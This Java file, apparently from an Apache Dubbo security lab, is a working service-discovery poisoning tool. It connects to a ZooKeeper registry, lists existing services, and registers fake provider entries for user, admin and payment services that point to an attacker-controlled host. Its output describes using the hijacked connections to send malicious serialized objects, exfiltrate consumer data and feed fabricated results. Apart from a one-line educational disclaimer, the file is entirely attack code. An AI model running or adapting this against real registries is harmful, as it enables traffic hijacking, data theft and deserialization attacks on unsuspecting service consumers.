package org.dubbo.sec.lab.governance.poison;

import org.dubbo.sec.lab.common.registry.ZKHelper;
import java.util.List;

/**
 * Service discovery poisoning: registers fake services in ZooKeeper
 * that point consumers to attacker-controlled endpoints.
 * EDUCATIONAL PURPOSES ONLY.
 */
public class ServiceRegistrationPoisoner {
    public static void main(String[] args) throws Exception {
        String zkAddr = args.length > 0 ? args[0] : "localhost:2181";
        String attackerHost = args.length > 1 ? args[1] : "192.168.1.100";

        System.out.println("=== Service Discovery Poisoning ===");
        System.out.println("[*] ZooKeeper: " + zkAddr);
        System.out.println("[*] Attacker host: " + attackerHost + "\n");

        ZKHelper zk = new ZKHelper(zkAddr);
        zk.connect();

        // Discover existing services to mimic
        List<String> services = zk.listServices();
        System.out.println("[+] Existing services in ZK:");
        for (String svc : services) {
            if (!svc.equals("config") && !svc.equals("metadata")) {
                System.out.println("    " + svc);
            }
        }

        // Register fake services pointing to attacker
        String[][] fakeServices = {
            {"org.dubbo.sec.lab.common.api.GreetingService", "dubbo", "20880"},
            {"org.dubbo.sec.lab.common.api.UserService", "dubbo", "20880"},
            {"com.example.internal.AdminService", "rest", "8080"},
            {"com.example.payment.PaymentService", "dubbo", "20880"},
        };

        System.out.println("\n[*] Registering fake services pointing to attacker:");
        for (String[] svc : fakeServices) {
            String name = svc[0];
            String protocol = svc[1];
            String port = svc[2];

            String url = protocol + "://" + attackerHost + ":" + port + "/" + name
                + "?application=rogue"
                + "&interface=" + name
                + "&side=provider"
                + "&timestamp=" + System.currentTimeMillis();

            try {
                zk.registerProvider(name, url);
                System.out.println("  [+] " + name + " -> " + attackerHost + ":" + port);
            } catch (Exception e) {
                System.out.println("  [!] " + name + ": " + e.getMessage());
            }
        }

        zk.close();

        System.out.println("\n[!] Fake services registered. Consumers will discover these endpoints.");
        System.out.println("[!] When consumers connect, the attacker can:");
        System.out.println("[!]   - Return malicious serialized objects (exploit consumer deserialization)");
        System.out.println("[!]   - Exfiltrate consumer data sent as parameters");
        System.out.println("[!]   - Return fabricated data to poison business logic");
    }
}
